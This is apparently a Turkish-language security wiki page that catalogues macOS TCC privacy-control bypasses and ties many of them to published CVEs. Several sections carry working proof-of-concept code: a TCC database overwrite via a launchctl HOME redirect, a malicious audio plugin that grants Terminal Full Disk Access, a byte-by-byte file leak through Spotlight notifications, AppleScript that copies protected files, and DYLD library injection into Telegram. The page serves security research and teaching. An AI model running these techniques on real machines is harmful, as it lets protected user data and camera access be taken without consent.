# <span class="translation-source-anchor" id="macos-tcc-bypassları"></span><span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCC Atlama Yöntemleri

{{#include ../../../../../banners/hacktricks-training.md}}

TCC izin depolaması ve Automation gönderen/hedef ilişkilendirmesi hakkında bilgi için [macOS TCC genel bakışına](../index.html#identify-apple-events-sender-and-target-grants) bakın.

## <span class="translation-source-anchor" id="by-functionality"></span>İşlevselliğe göre

### <span class="translation-source-anchor" id="yazma-bypassı"></span><span class="translation-source-anchor" id="write-bypass"></span>Yazma Korumasını Atlatma

Bu bir atlatma yöntemi değil, TCC'nin çalışma şeklidir: **Yazmaya karşı koruma sağlamaz**. Terminal'in **bir kullanıcının Masaüstünü okuma erişimi yoksa bile buraya yazabilir**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Yeni **dosyaya** , **oluşturan uygulamaya** dosyayı okuma erişimi vermek için **genişletilmiş `com.apple.macl` özniteliği** eklenir.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC Tıklama Tuzağı

Kullanıcının fark etmeden **kabul etmesini** sağlamak için **TCC isteminin üzerine bir pencere yerleştirmek** mümkündür. Bir PoC'yi [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking). adresinde bulabilirsiniz.<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="rastgele-adla-tcc-isteği"></span><span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>İstenilen adla TCC isteği

Saldırgan, **`Info.plist`** içinde herhangi bir ada sahip uygulamalar **oluşturabilir** (ör. Finder, Google Chrome...) ve bu uygulamaların TCC korumalı bir konuma erişim istemesini sağlayabilir. Kullanıcı, erişimi isteyenin meşru uygulama olduğunu düşünecektir.\
Ayrıca, **meşru uygulamayı Dock'tan kaldırıp yerine sahte olanı koymak** mümkündür, böylece kullanıcı sahte olana (aynı simgeyi kullanabilir) tıkladığında, bu sahte uygulama meşru uygulamayı çağırabilir, TCC izinleri isteyebilir ve kötü amaçlı yazılım çalıştırabilir; bu da kullanıcının erişimi meşru uygulamanın istediğine inanmasına yol açar.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Daha fazla bilgi ve PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH Atlatması

Varsayılan olarak **SSH üzerinden erişim "Tam Disk Erişimi"ne sahipti**. Bunu devre dışı bırakmak için listede bulunması ancak devre dışı bırakılmış olması gerekir (listeden kaldırmak bu ayrıcalıkları kaldırmaz):<sup>[[2]](#references)</sup>

![İstenilen adla TCC isteği - SSH Atlatması: Varsayılan olarak SSH üzerinden erişim "Tam Disk Erişimi"ne sahipti. Bunu devre dışı bırakmak için listede bulunması ancak devre dışı bırakılmış olması gerekir (listeden kaldırmak...](<../../../../../images/image (1077).png>)

Burada bazı **kötü amaçlı yazılımların bu korumayı nasıl atlatabildiğine** dair örnekler bulabilirsiniz:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> SSH'yi etkinleştirmek için artık **Tam Disk Erişimi** gerektiğini unutmayın.

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Uzantıları işleme - CVE-2022-26767

Dosyalara, **belirli bir uygulamaya dosyayı okuma izni** vermek için **`com.apple.macl`** özniteliği eklenir. Bu öznitelik, bir dosya uygulamanın üzerine **sürüklenip\&bırakıldığında** ayarlanır, veya kullanıcı bir dosyayı **varsayılan uygulamayla** açmak için dosyaya **çift tıkladığında**.

Bu nedenle kullanıcı, tüm uzantıları işlemek üzere **kötü amaçlı bir uygulama kaydedebilir** ve Launch Services'i çağırarak herhangi bir dosyayı **açabilir** (böylece kötü amaçlı dosyaya dosyayı okuma izni verilir).<sup>[[23]](#references)</sup>

### iCloud

**`com.apple.private.icloud-account-access`** yetkisi sayesinde **`com.apple.iCloudHelper`** XPC hizmetiyle iletişim kurmak ve **iCloud belirteçlerini almak** mümkün.

**iMovie** ve **Garageband** bu yetkiye ve buna olanak tanıyan başka yetkilere sahipti.

Bu yetkiyle **iCloud belirteçlerini alma** açığından yararlanma hakkında daha fazla **bilgi** için şu konuşmaya bakın: [**#OBTS v5.0: "Mac'inizde Olan Mac'inizde Kalır, Peki Apple'ın iCloud'unda Ne Olur?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="darwin-notification-adları-üzerinden-spotlight-importer-leakage"></span><span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Darwin bildirim adları üzerinden Spotlight içe aktarıcısında veri sızıntısı

Bir Spotlight içe aktarıcısı, normal bir süreç Tam Disk Erişimi olmadan dosyayı okuyamasa bile Spotlight'ın `GetMetadataForFile` geri çağrısına ilettiği dosyayı okuyabilir. [TCC tarafından yetkilendirilmiş bir sürece kod enjekte etmenin](../macos-tcc-credential-and-data-theft.md) aksine, bu yöntem için içe aktarıcı yükleyebilen ve uygun bir Spotlight dizinleme olayını tetikleyebilen yerel erişim gerekir. İçe aktarıcı korumalı alandadır; ancak yalnızca ad taşıyan Darwin bildirimleri, bu korumalı alanın dışındaki bir dinleyiciye bayt aktarabilir. Bu bir veri sızıntısı kanalıdır; içe aktarıcıdan root yetkisine veya rastgele dosyalara erişim yolu değildir.<sup>[[24]](#references)</sup>

Hedef dosya türünü içe aktarıcının `Info.plist` dosyasındaki `CFBundleDocumentTypes` → `LSItemContentTypes` altında bildirin, ardından paketi `~/Library/Spotlight/` dizinine ya da bir uygulamanın `Contents/Library/Spotlight/` dizinine yükleyin. Kaydı `mdimport -L` ile kontrol edin. [Spotlight içe aktarıcıları bölümü](../../../../macos-auto-start-locations.md#spotlight-plugins), paket konumlandırma ve dosya türü eşleştirme konularını ele alır. İçe aktarıcı yalnızca Spotlight'ın kendisini seçtiği dosyaları alır; genellikle mevcut bir içe aktarıcı önceliklidir. macOS 26 Tahoe'da bildirilen testlerde `mdimport -i` komutu, özyinelemeli dizinlemeyi hemen ve güvenilir biçimde zorlamadı; `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` ise bu içe aktarıcının bildirdiği UTI'lerin yeniden içe aktarılmasını istedi.<sup>[[24]](#references)</sup>

Kanalı sınamak için korumalı alanın dışında `notifyutil -w TEST_TEST_TEST` komutuyla bir dinleyici başlatın; ardından `CFNotificationCenterGetDarwinNotifyCenter()` ile `NULL` nesnesi ve `userInfo` kullanarak bildirim gönderin. `userInfo` yükü taşıyan dağıtılmış bir bildirimin aksine, Darwin bildirimi yalnızca adını taşır. İkili veriler için harici dinleyiciyi `notify_register_dispatch` kullanarak `0` ile `255` arasındaki ondalık adlara kaydedin; her geri çağrının kaydını karşılık gelen bayt değeriyle eşleyin. `GetMetadataForFile` içinde yalnızca Spotlight'ın sağladığı `pathToFile` yolunu okuyun ve her baytı ondalık bir bildirim adı olarak gönderin:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Dinleyici, TCC tarafından korunan dosyayı kendisi okumak yerine bayt dizisini yeniden oluşturur. Yayımlanan PoC, macOS 26'da SIP etkin durumdayken, Tam Disk Erişimi olmayan bir terminalden `knowledgeC.db` dosyasının ilk 64 baytını kurtardı. Bu düşük bant genişlikli bir yöntemdir ve toplu kopyalama için güvenilir değildir: Spotlight hedef dosyayı dizine eklemeyebilir veya yeniden dizine eklemeyebilir; eşzamanlı içe aktarıcı örnekleri de bildirim akışlarını birbirine karıştırabilir. Diğer korumalı alan sınırı mekanizmaları için [macOS Korumalı Alanında Hata Ayıklama ve Aşma](../../macos-sandbox/macos-sandbox-debug-and-bypass/) sayfasına bakın.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Otomasyon

**`kTCCServiceAppleEvents`** iznine sahip bir uygulama **diğer uygulamaları denetleyebilir**. Bu, **diğer uygulamalara verilmiş izinleri kötüye kullanabileceği** anlamına gelir.<sup>[[2]](#references)</sup>

Apple Script'ler hakkında daha fazla bilgi için şuraya bakın:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Örneğin, bir uygulamanın **`iTerm` üzerinde Otomasyon izni** varsa; bu örnekte **`Terminal`** , iTerm'e erişebilir:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>iTerm üzerinden

FDA'ya sahip olmayan Terminal, ona sahip olan iTerm'i çağırıp eylemleri gerçekleştirmek için kullanabilir:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Finder üzerinden

Ya da Finder üzerinden erişimi olan bir uygulama, bunun gibi bir betik çalıştırabilir:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="uygulamaya-göre-davranış"></span><span class="translation-source-anchor" id="by-app-behaviour"></span>Uygulama davranışıyla

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Kullanıcı alanındaki **tccd arka plan programı** , TCC kullanıcı veritabanına şu konumdan erişmek için **`HOME`** **ortam** değişkenini kullanıyordu: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

[Bu Stack Exchange gönderisine](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) göre ve TCC arka plan programı mevcut kullanıcının etki alanında `launchd` aracılığıyla çalıştığından, Kendisine aktarılan **tüm ortam değişkenlerini denetlemek** mümkündür.<sup>[[19]](#references)</sup>\
Böylece bir **saldırgan, `$HOME` ortam** değişkenini, bir **denetimi altındaki** **dizine** işaret edecek şekilde **`launchctl`** içinde ayarlayabilir, **TCC** arka plan sürecini **yeniden başlatabilir** ve ardından **TCC veritabanını doğrudan değiştirebilir** ; böylece son kullanıcıya hiç sormadan kendisine **kullanılabilir tüm TCC yetkilerini** verebilir.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Notlar

Notlar'ın TCC tarafından korunan konumlara erişimi vardı, ancak yeni oluşturulan bir not **korumasız bir konumda saklanıyordu**. Bu nedenle saldırgan, Notlar'dan korumalı bir dosyayı nota kopyalamasını isteyebilir ve ardından korumasız konumdaki sonuç veriye erişebilirdi:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### CVE-2021-30782 - Translocation

`libsecurity_translocate` kitaplığını kullanan `/usr/libexec/lsd` ikilisi, **nullfs** bağlama noktası oluşturmasına olanak tanıyan `com.apple.private.nullfs_allow` yetkisine ve `com.apple.private.tcc.allow` yetkisine sahipti Tüm dosyalara erişmek için **`kTCCServiceSystemPolicyAllFiles`** ile.

"Library" dizinine karantina özniteliği eklemek, **`com.apple.security.translocation`** XPC hizmetini çağırmak ve böylece Library dizininin **`$TMPDIR/AppTranslocation/d/d/Library`** konumuna eşlenmesini sağlamak mümkündü; bu konumda Library içindeki tüm belgelere **erişilebiliyordu**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProvider sembolik bağlantı yarışı

Dosya işlemlerini **ayrıcalıklı bir yardımcı sürece** (burada **`fileproviderd`** / `Files.app`) devreden uygulamalar, öğeleri **kullanıcı adına** kopyalar veya taşır; dolayısıyla kopyalama, çağıranın değil yardımcının ayrıcalıklarıyla yürütülür.

Jamf Threat Labs, işlemden önce yapılan sembolik bağlantı doğrulamasının **yarış durumuna sokulabileceğini** gösterdi: saldırgan, (denetlenen) yolun **son** bileşenine sembolik bağlantı yerleştirmek yerine, saldırgan, yolun **ara** dizinlerinden birini **kopyalama başladıktan sonra** değiştirir. Ayrıcalıklı yardımcı süreç daha sonra saldırganın denetimindeki bağlantıyı izleyerek **hiçbir uyarı göstermeden** TCC tarafından korunan konumları okur/yazar.<sup>[[5]](#references)</sup>

Yolunda rastgele bir UUID ile **korunmayan** dizinler (örneğin `~/Library/Mobile Documents/com~apple~CloudDocs`), saldırgan tam yolu tahmin edip yarışı tetikleyebildiğinden en kolay hedeflerdir.

> [!TIP]
> Aranması gereken genel örüntü şudur: **bir yolu birden fazla kez çözen her ayrıcalıklı süreç** (önce denetle, sonra kullan yaklaşımı veya kaynakla hedefi ayrı ayrı çözen `rename()`/`copyfile()`), yolun ortasındaki bir dizin değiştirilerek yarış durumuna sokulabilir. Bu açığı gerçekten kapatanlar yalnızca `O_NOFOLLOW_ANY`, zaten açılmış bir dizin FD'si üzerinde `openat()` kullanılması veya `realpath()` + yeniden doğrulamadır.

Daha fazla bilgi için [**Jamf Threat Labs yazısına**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/) bakın.<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3`, ortam değişkenleriyle çalışan bir günlükleme kancası ekleyen `SQLITE_ENABLE_SQLLOG` seçeneğiyle derlenebilir ([upstream `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – **açılan her veritabanı** için, **veritabanı dosyasının bir kopyası** ve SQL ifadelerinin günlüğü `path` konumuna yazılır (dizin önceden mevcut olmalıdır).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – DB her açıldığında/eklendiğinde mevcut kopyayı yeniden kullanmak yerine **yeni bir kopya oluşturur** .
- **`SQLITE_SQLLOG_CONDITIONAL`** – yalnızca ana DB'nin yanında bir `<database>-sqllog` dosya varsa bağlantıyı günlüğe kaydeder.

Bu değişkeni **FDA** yetkisine sahip ve SQLite veritabanlarını açan bir sürece aktarabilirseniz, korumalı veritabanlarını denetiminizdeki bir dizine **memnuniyetle kopyalar** . Hedef dosya adı saldırganın denetimindeki verilerden türetildiğinden, **hedef konuma yerleştirilmiş bir sembolik bağlantı** , aynı ilkel işlemi hedef sürecin ayrıcalıklarıyla **keyfî dosya yazma** işlemine dönüştürür.

### <span class="translation-source-anchor" id="sqlite_auto_trace"></span>**SQLite otomatik izleme**

Ortam değişkeni **`SQLITE_AUTO_TRACE`** ayarlanırsa, **`libsqlite3.dylib`** kitaplığı tüm SQL sorgularını **günlüğe kaydetmeye** başlar. Bu kitaplığı birçok uygulama kullandığından, tüm SQLite sorgularını günlüğe kaydetmek mümkündü.<sup>[[22]](#references)</sup>

Bazı Apple uygulamaları, TCC tarafından korunan bilgilere erişmek için bu kitaplığı kullanıyordu.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="env-var-ile-yönlendirilen-dosya-yazma-işlemlerini-araştırma"></span><span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Ortam değişkenlerinin yönlendirdiği dosya yazma işlemlerini araştırma

Önceki iki örnek aynı genel tekniğin örnekleridir ve benzerlerini araştırmaya değer: **TCC ayrıcalıklı uygulamalara yüklenen çerçeveler genellikle hata ayıklama/günlükleme ortam değişkenlerini açığa çıkarır; bunlar sürecin çağıranın belirlediği bir yola dosya oluşturmasını sağlar**.

Bulma iş akışı:

1. FDA veya başka bir cazip TCC izni (`Music`, `TV`, `Terminal`, MDM aracıları...) olan bir hedef seçin ve bağlandığı çerçeveleri listeleyin (`otool -L`, `vmmap`).
2. Bu çerçevelerde `getenv` dizelerini arayın: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Aday değişkenleri `launchctl setenv NAME /path/you/control` aracılığıyla ayarlayın, uygulamayı başlatın ve dosya sisteminde ne yaptığını `fs_usage -w -f filesys <pid>` veya `sudo fs_usage | grep <path>` ile izleyin.
4. Süreç dizininizde bir dosya **oluşturuyor veya yeniden adlandırıyorsa** , elinizde bir yazma ilkel işlemi vardır: hedefi bir sembolik bağlantıya yönlendirin (ya da yukarıdaki CVE-2024-44131 örneğindeki gibi bir ara dizin üzerinde yarış durumu oluşturun) ve işlemi `~/Library/Application Support/com.apple.TCC/TCC.db` konumuna yönlendirin.

> [!TIP]
> Bunu sınırlayan iki şey var. İlk olarak, **`DYLD_*` değişkenleri, uygulama aşağıdaki yetkilendirmeyle gelmediği sürece güçlendirilmiş çalışma zamanı ikililerinde yok sayılır** [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) yetkilendirmesi ("uygulamanın dinamik bağlayıcı ortam değişkenlerinden etkilenip etkilenemeyeceğini belirten bir Boole değeri; bu değişkenleri uygulamanızın sürecine kod eklemek için kullanabilirsiniz") — ayrıca [Notarizasyon: güçlendirilmiş çalışma zamanı](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/) yazısına bakın. İkinci olarak Apple, bildirildikçe çerçevelere özgü hata ayıklama değişkenlerini kaldırır; bu nedenle macOS'un bir sürümünde çalışan bir değişken, sonraki sürümde çoğu zaman artık kullanılamaz. Bir değişkeni ayarladıktan sonra uygulama sessizce başlatmayı reddederse, o değişkenin zaten filtrelendiğini varsayın.<sup>[[7]](#references)[[8]](#references)</sup>

Bağlayıcı değişkenleriyle yapılan eşdeğer numara için [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) yazısına bakın.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple Uzaktan Masaüstü

Root olarak bu hizmeti etkinleştirebilirsiniz; böylece **ARD aracısı tam disk erişimine sahip olur** ve bir kullanıcı bu erişimi kötüye kullanarak yeni bir **TCC kullanıcı veritabanı** kopyalamasını sağlayabilir.

## <span class="translation-source-anchor" id="nfshomedirectory-ile"></span><span class="translation-source-anchor" id="by-nfshomedirectory"></span>**NFSHomeDirectory** aracılığıyla

TCC, kullanıcıya özgü kaynaklara erişimi denetlemek için kullanıcının HOME klasöründe **$HOME/Library/Application Support/com.apple.TCC/TCC.db** konumunda bir veritabanı kullanır.\
Bu nedenle, kullanıcı, $HOME ortam değişkenini **başka bir klasöre** işaret edecek şekilde ayarlayarak TCC'yi yeniden başlatmayı başarırsa **/Library/Application Support/com.apple.TCC/TCC.db** konumunda yeni bir TCC veritabanı oluşturabilir ve TCC'yi herhangi bir uygulamaya istediği TCC iznini vermesi için kandırabilir.

> [!TIP]
> Apple'ın, kullanıcının profilinde saklanan **`NFSHomeDirectory`** özniteliğindeki ayarı **`$HOME` değeri** olarak kullandığını unutmayın; dolayısıyla bu değeri değiştirme iznine (**`kTCCServiceSystemPolicySysAdminFiles`**) sahip bir uygulamayı ele geçirirseniz, TCC'yi atlatmak için bu seçeneği **silah olarak kullanabilirsiniz** .

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Dizin İzlencesi](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**İlk POC** , [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) ve kullanıcının **HOME** klasörünü değiştirmek için [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) kullanır.

1. Hedef uygulama için bir _csreq_ blob'u alın.
2. Gerekli erişimi ve _csreq_ blob'unu içeren sahte bir _TCC.db_ dosyası yerleştirin.
3. Kullanıcının Directory Services kaydını [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) ile dışa aktarın.
4. Kullanıcının ev dizinini değiştirmek için Directory Services kaydını düzenleyin.
5. Düzenlenmiş Directory Services kaydını [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) ile içe aktarın.
6. Kullanıcının _tccd_ sürecini durdurup yeniden başlatın.

İkinci POC'de, `com.apple.private.tcc.allow` değeri `kTCCServiceSystemPolicySysAdminFiles` olan **`/usr/libexec/configd`** kullanılıyordu.\
**`configd`** sürecini **`-t`** seçeneğiyle çalıştırmak mümkündü; saldırgan yüklenecek **özel bir Bundle** belirtebilirdi. Bu nedenle istismar, kullanıcının **yerine geçer** **`dsexport`** ve **`dsimport`** yöntemini **`configd` kod enjeksiyonunu** kullanır.

Daha fazla bilgi için [**orijinal rapora**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/) bakın.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="process-injection-ile"></span><span class="translation-source-anchor" id="by-process-injection"></span>Süreç enjeksiyonu aracılığıyla

Bir sürecin içine kod enjekte etmek ve TCC ayrıcalıklarını kötüye kullanmak için farklı teknikler vardır:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Ayrıca, TCC'yi atlatmak için en yaygın kullanılan süreç enjeksiyonu, **eklentiler (kitaplık yükleme)** aracılığıyladır.\
Eklentiler, genellikle kitaplık veya plist biçimindeki ek kodlardır; **ana uygulama tarafından yüklenir** ve onun bağlamında çalışırlar. Bu nedenle, ana uygulamanın TCC tarafından kısıtlanan dosyalara erişimi varsa (verilen izinler veya yetkilendirmeler aracılığıyla), **özel kod da bu erişime sahip olur**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Dizin İzlencesi

Uygulamanın `/System/Library/CoreServices/Applications/Directory Utility.app` **`kTCCServiceSystemPolicySysAdminFiles`** yetkilendirmesi vardı, **`.daplug`** uzantılı eklentiler yüklüyordu ve **güçlendirilmiş çalışma zamanına sahip değildi** .

Bu CVE'yi silahlandırmak için **`NFSHomeDirectory`** , **kullanıcının TCC veritabanını ele geçirmek** ve TCC'yi atlatmak amacıyla (önceki yetkilendirmeden yararlanılarak) **değiştirilir** .

Daha fazla bilgi için [**orijinal rapora**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/) göz atın.<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

**`/usr/sbin/coreaudiod`** ikili dosyası, `com.apple.security.cs.disable-library-validation` ve `com.apple.private.tcc.manager` yetkilendirmelerine sahipti. İlki **kod enjeksiyonuna izin verirken** , ikincisi ona **TCC'yi yönetme** erişimi sağlıyordu.

Bu ikili dosya, `/Library/Audio/Plug-Ins/HAL` klasöründeki **üçüncü taraf eklentilerin** yüklenmesine izin veriyordu. Böylece, aşağıdaki PoC ile **bir eklenti yüklemek ve TCC izinlerini kötüye kullanmak** mümkün oluyordu:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Daha fazla bilgi için [**orijinal rapora**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/) göz atın.<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Aygıt Soyutlama Katmanı (DAL) Eklentileri

Core Media I/O aracılığıyla kamera akışı açan sistem uygulamaları ( **`kTCCServiceCamera`** yetkisine sahip uygulamalar), SIP tarafından kısıtlanmayan `/Library/CoreMediaIO/Plug-Ins/DAL` konumundaki bu eklentileri **süreç içinde yükler** .

Buraya yaygın **kurucuya** sahip bir kitaplık koymak, **kod enjekte etmek** için yeterlidir.

Birkaç Apple uygulaması bu güvenlik açığından etkileniyordu.

### Firefox

Firefox uygulaması `com.apple.security.cs.disable-library-validation` ve `com.apple.security.cs.allow-dyld-environment-variables` yetkilendirmelerine sahipti:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Bunu kolayca nasıl istismar edeceğiniz hakkında daha fazla bilgi için [**orijinal rapora göz atın**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

`/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` ikili dosyası **`com.apple.private.tcc.allow`** ve **`com.apple.security.get-task-allow`** yetkilendirmelerine sahipti; bu da süreç içine kod enjekte edilmesine ve TCC ayrıcalıklarının kullanılmasına olanak tanıyordu.

### CVE-2023-26818 - Telegram

Telegram, **`com.apple.security.cs.allow-dyld-environment-variables`** ve **`com.apple.security.cs.disable-library-validation`** yetkilendirmelerine sahipti; dolayısıyla bunları kötüye kullanarak kamera kaydı gibi **izinlerine erişmek** mümkündü. Bulabilirsiniz: [**yazıda yükü**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Kitaplığı yüklemek için env değişkeninin nasıl kullanılacağına dikkat edin. Bu kitaplığı içeri aktarmak üzere özel bir **plist** oluşturuldu ve başlatmak için **`launchctl`** kullanıldı:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

